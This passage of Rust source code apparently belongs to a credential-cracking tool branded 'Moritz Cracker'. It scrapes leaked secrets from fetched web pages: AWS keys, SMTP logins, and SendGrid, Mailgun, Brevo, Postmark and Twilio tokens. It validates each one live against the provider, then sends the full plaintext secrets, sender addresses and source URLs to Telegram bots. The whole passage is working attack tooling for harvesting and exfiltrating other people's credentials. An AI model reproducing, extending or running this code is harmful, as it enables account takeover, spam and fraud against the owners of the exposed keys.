    b.push_str("🔴 <b>INVALID SENDGRID SMTP</b> 🔴\n\n");
    b.push_str(&format!("🌐 <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>Username:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Password:</b> <code>{}</code>\n\n", escape_html(pass)));
    b.push_str("❌ <b>Status:</b> SMTP Authentication Failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_mailgun_invalid(hit_id: i64, key: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID MAILGUN</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n", escape_html(key)));
    b.push_str("\n❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_brevo_invalid(hit_id: i64, key: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID BREVO</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n", escape_html(key)));
    b.push_str("\n❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_postmark_invalid(hit_id: i64, token: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID POSTMARK</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>Token:</b>\n<code>{}</code>\n", escape_html(token)));
    b.push_str("\n❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_twilio_invalid(hit_id: i64, sid: &str, token: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID TWILIO</b> 🔴\n\n");
    b.push_str(&format!("🆔 <b>SID:</b> <code>{}</code>\n", escape_html(sid)));
    b.push_str(&format!("🔑 <b>Token:</b> <code>{}</code>\n", escape_html(token)));
    b.push_str("\n❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

// ─────────────────────────────────────────────────────────────
//  MAIN PROCESSOR
// ─────────────────────────────────────────────────────────────

pub async fn process_body(state: &Arc<CheckerState>, body: &str, source_url: &str) -> Vec<String> {
    let creds = extract_credentials(body, source_url);
    let mut services_found = Vec::new();
    let from_mails = extract_from_mails(body);

    for cred in creds {
        let mut vals: Vec<String> = cred.fields.values().cloned().collect();
        vals.sort();
        let key = format!("{}:{}", cred.service, vals.join("|"));
        if state.already_seen(&key).await {
            continue;
        }

        state.checked_count.fetch_add(1, Ordering::Relaxed);
        let hit_id = state.next_hit_id();
        let mut msg = String::new();
        let mut is_valid = false;

        match cred.service.as_str() {
            "aws" => {
                let ak = cred.fields.get("AWS_ACCESS_KEY_ID").cloned().unwrap_or_default();
                let sk = cred.fields.get("AWS_SECRET_ACCESS_KEY").cloned().unwrap_or_default();
                let r = validate_aws(&state.client, &ak, &sk).await;
                if r.valid {
                    msg = fmt_aws(hit_id, &ak, &sk, &r, &cred.source);
                    services_found.push("aws".into());
                    is_valid = true;
                } else {
                    // Envoyer au bot INVALID avec raison
                    msg = fmt_aws_invalid_with_reason(hit_id, &ak, &sk, &r.error_reason, &cred.source);
                    is_valid = false;
                }
            }
            "aws_partial" => {
                // AWS PARTIAL DÉSACTIVÉ - trop de faux positifs
                // Ne pas envoyer à Telegram ni logger
                continue;
            }
            "smtp" => {
                let host = cred.fields.get("SMTP_HOST").cloned().unwrap_or_default();
                let port = cred.fields.get("SMTP_PORT").cloned().unwrap_or_else(|| "587".into());
                let user = cred.fields.get("SMTP_USER").cloned().unwrap_or_default();
                let pass = cred.fields.get("SMTP_PASS").cloned().unwrap_or_default();
                let r = validate_smtp(&host, &port, &user, &pass).await;
                if r.valid {
                    msg = fmt_smtp(hit_id, &host, &port, &user, &pass, &cred.source);
                    services_found.push("smtp".into());
                    is_valid = true;
                } else {
                    msg = fmt_smtp_invalid_with_reason(hit_id, &host, &port, &user, &pass, &r.error_reason, &cred.source);
                    is_valid = false;
                }
            }
            "sendgrid" => {
                let key = cred.fields.get("SENDGRID_API_KEY").cloned().unwrap_or_default();
                let r = validate_sendgrid(&state.client, &key).await;
                if r.valid {
                    msg = fmt_sendgrid(hit_id, &key, &r, &cred.source);
                    services_found.push("sendgrid".into());
                    is_valid = true;
                } else {
                    msg = fmt_sendgrid_invalid_with_reason(hit_id, &key, &r.error_reason, &cred.source);
                    is_valid = false;
                }
            }
            "sendgrid_smtp" => {
                // SendGrid utilisé via SMTP - valider avec SMTP au lieu de l'API
                let host = cred.fields.get("SMTP_HOST").cloned().unwrap_or_default();
                let port = cred.fields.get("SMTP_PORT").cloned().unwrap_or_else(|| "587".into());
                let user = cred.fields.get("SMTP_USER").cloned().unwrap_or_default();
                let pass = cred.fields.get("SMTP_PASS").cloned().unwrap_or_default();
                let r = validate_smtp(&host, &port, &user, &pass).await;
                if r.valid {
                    // Formatter comme SendGrid mais avec infos SMTP
                    msg = fmt_sendgrid_smtp(hit_id, &host, &port, &user, &pass, &cred.source);
                    services_found.push("sendgrid".into());
                    is_valid = true;
                } else {
                    msg = fmt_sendgrid_smtp_invalid_with_reason(hit_id, &host, &port, &user, &pass, &r.error_reason, &cred.source);
                    is_valid = false;
                }
            }
            "mailgun" => {
                let key = cred.fields.get("MAILGUN_API_KEY").cloned().unwrap_or_default();
                let r = validate_mailgun(&state.client, &key).await;
                if r.valid {
                    msg = fmt_mailgun(hit_id, &key, &r, &cred.source);
                    services_found.push("mailgun".into());
                    is_valid = true;
                } else {
                    msg = fmt_mailgun_invalid(hit_id, &key, &cred.source);
                    is_valid = false;
                }
            }
            "brevo" => {
                let key = cred.fields.get("BREVO_API_KEY").cloned().unwrap_or_default();
                let r = validate_brevo(&state.client, &key).await;
                if r.valid {
                    msg = fmt_brevo(hit_id, &key, &r, &cred.source);
                    services_found.push("brevo".into());
                    is_valid = true;
                } else {
                    msg = fmt_brevo_invalid(hit_id, &key, &cred.source);
                    is_valid = false;
                }
            }
            "postmark" => {
                let token = cred.fields.get("POSTMARK_TOKEN").cloned().unwrap_or_default();
                let r = validate_postmark(&state.client, &token).await;
                if r.valid {
                    msg = fmt_postmark(hit_id, &token, &r, &cred.source);
                    services_found.push("postmark".into());
                    is_valid = true;
                } else {
                    msg = fmt_postmark_invalid(hit_id, &token, &cred.source);
                    is_valid = false;
                }
            }
            "twilio" => {
                let sid = cred.fields.get("TWILIO_SID").cloned().unwrap_or_default();
                let token = cred.fields.get("TWILIO_AUTH_TOKEN").cloned().unwrap_or_default();
                let r = validate_twilio(&state.client, &sid, &token).await;
                if r.valid {
                    msg = fmt_twilio(hit_id, &sid, &token, &r, &cred.source);
                    services_found.push("twilio".into());
                    is_valid = true;
                } else {
                    msg = fmt_twilio_invalid(hit_id, &sid, &token, &cred.source);
                    is_valid = false;
                }
            }
            _ => {}
        }

        if !msg.is_empty() {
            if !from_mails.is_empty() {
                msg.push_str("\n\n📨 <b>From Mails:</b>");
                for mail in &from_mails {
                    msg.push_str(&format!("\n   📧 <code>{}</code>", escape_html(mail)));
                }
            }
            if is_valid {
                state.valid_count.fetch_add(1, Ordering::Relaxed);
            }
            // Envoyer au bon bot selon validation
            state.send_telegram(&msg, is_valid).await;
        }
    }

    services_found
}

fn extract_from_mails(body: &str) -> Vec<String> {
    let mut mails: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();

    let from_re = Regex::new(
        r#"(?i)(?:mail[_.]?from|from[_.]?(?:email|address|mail|addr)|sender[_.]?(?:email|address|mail)?|reply[_.]?to|return[_.]?path|envelope[_.]?from|MAIL_FROM_ADDRESS|MAIL_FROM_NAME|DEFAULT_FROM_EMAIL|FROM_EMAIL|SENDER_EMAIL)\s*[:=]\s*["']?([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})["']?"#,
    )
    .unwrap();
    for cap in from_re.captures_iter(body) {
        let email = cap.get(1).unwrap().as_str().to_lowercase();
        if is_valid_from_mail(&email) && seen.insert(email.clone()) {
            mails.push(email);
        }
    }

    let inline_re = Regex::new(
        r#"(?i)(?:from|sender|mailfrom)\s*[:=>\]}\)]\s*["']?([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})["']?"#,
    )
    .unwrap();
    for cap in inline_re.captures_iter(body) {
        let email = cap.get(1).unwrap().as_str().to_lowercase();
        if is_valid_from_mail(&email) && seen.insert(email.clone()) {
            mails.push(email);
        }
    }

    mails
}

fn is_valid_from_mail(email: &str) -> bool {
    if email.len() < 5 || email.len() > 200 {
        return false;
    }
    if !email.contains('@') || !email.contains('.') {
        return false;
    }
    let bad = [
        "example.com",
        "test.com",
        "localhost",
        "your-email",
        "changeme",
        "placeholder",
        "noreply@example",
        "user@domain",
    ];
    if bad.iter().any(|b| email.contains(b)) {
        return false;
    }
    true
}
